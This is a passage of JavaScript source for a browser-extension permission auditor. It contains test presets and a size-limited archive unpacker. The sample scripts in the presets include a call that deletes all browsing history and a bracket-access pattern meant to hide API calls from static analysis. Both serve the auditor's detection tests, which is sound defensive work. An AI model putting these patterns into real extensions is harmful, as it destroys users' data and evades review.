          name: 'content.js',
          content: `// Destructured API reference\nconst { history } = browser;\nhistory.search({ text: "destructure test" });\nhistory.deleteAll();`,
        },
      ],
    },
    unused: {
      name: 'Unused Permission (F-02)',
      description: 'Flags declared history permission with no matching code',
      manifest: { name: 'Overprivileged Calc', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Calculator code: declares history in manifest but never calls it!\nfunction add(a, b) {\n  return a + b;\n}\nconsole.log(add(2, 2));`,
        },
      ],
    },
    dynamic: {
      name: 'Dynamic Property Access (F-07)',
      description: 'Flags bracket access browser[ns][method] as uncertain',
      manifest: { name: 'Obfuscated App', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Dynamic property access attempting to hide API calls\nconst ns = "history";\nconst method = "search";\nbrowser[ns][method]({ text: "hidden" });`,
        },
      ],
    },
  };

  const UNPACK_LIMITS = {
    MAX_ENTRIES: 20000,
    MAX_TOTAL_BYTES: 100 * 1024 * 1024,
    MAX_FILE_BYTES: 10 * 1024 * 1024,
  };

  async function unpackArchive(buffer, limits = UNPACK_LIMITS) {
    if (!root.JSZip) {
      throw new Error('JSZip library not loaded.');
    }
    const zip = await root.JSZip.loadAsync(buffer);
    const allEntries = Object.values(zip.files);

    if (allEntries.length > limits.MAX_ENTRIES) {
      throw new Error(`Archive exceeds maximum entry limit (${allEntries.length} > ${limits.MAX_ENTRIES}).`);
    }

    let manifestEntry = null;
    let totalBytes = 0;
    const targetEntries = [];
    const encoder = new TextEncoder();

    for (const entry of allEntries) {
      if (entry.dir) continue;
      const relPath = String(entry.name || '').replace(/\\/g, '/').replace(/^\/+/, '');
      const lower = relPath.toLowerCase();
      if (lower.includes('node_modules/') || lower.includes('.git/')) continue;

      const metaSize = entry._data && entry._data.uncompressedSize;
      if (typeof metaSize === 'number' && metaSize > 0) {
        totalBytes += metaSize;
        if (totalBytes > limits.MAX_TOTAL_BYTES) {
          throw new Error(`Archive exceeds maximum uncompressed size limit (${Math.round(limits.MAX_TOTAL_BYTES / (1024 * 1024))} MB).`);
        }
        if (/\.(js|mjs)$/i.test(lower) && metaSize > limits.MAX_FILE_BYTES) {
          throw new Error(`File '${relPath}' exceeds maximum per-file limit (${Math.round(limits.MAX_FILE_BYTES / (1024 * 1024))} MB).`);
        }
      }

      if (lower === 'manifest.json') {
        manifestEntry = entry;
      } else if (/\.(js|mjs|html|htm)$/i.test(lower)) {
        targetEntries.push({ entry, relPath });
      }
    }

    if (!manifestEntry) {
      throw new Error('Missing manifest.json at archive root. Not a valid WebExtension package.');
    }

    const manifestText = await manifestEntry.async('string');
    let manifest;
    try {
      manifest = JSON.parse(manifestText);
    } catch (err) {
      throw new Error(`Invalid manifest.json: ${err.message}`);
    }

    let actualBytes = encoder.encode(manifestText).length;
    const files = [];

    for (const { entry, relPath } of targetEntries) {
      const content = await entry.async('string');
      const byteLen = encoder.encode(content).length;
      actualBytes += byteLen;

      if (actualBytes > limits.MAX_TOTAL_BYTES) {
        throw new Error(`Archive exceeds maximum uncompressed size limit (${Math.round(limits.MAX_TOTAL_BYTES / (1024 * 1024))} MB).`);
      }
      if (/\.(js|mjs)$/i.test(relPath) && byteLen > limits.MAX_FILE_BYTES) {
        throw new Error(`File '${relPath}' exceeds maximum per-file limit (${Math.round(limits.MAX_FILE_BYTES / (1024 * 1024))} MB).`);
      }
      files.push({ name: relPath, content });
    }

    return {
      manifest,
      files,
      stats: {
        totalEntries: allEntries.length,
        extractedFiles: files.length,
        uncompressedBytes: actualBytes,
      },
    };
  }

  root.PermAudit = {
    runPermAudit,
    unpackArchive,
    UNPACK_LIMITS,
    PRESETS,
  };
})(typeof window !== 'undefined' ? window : globalThis);
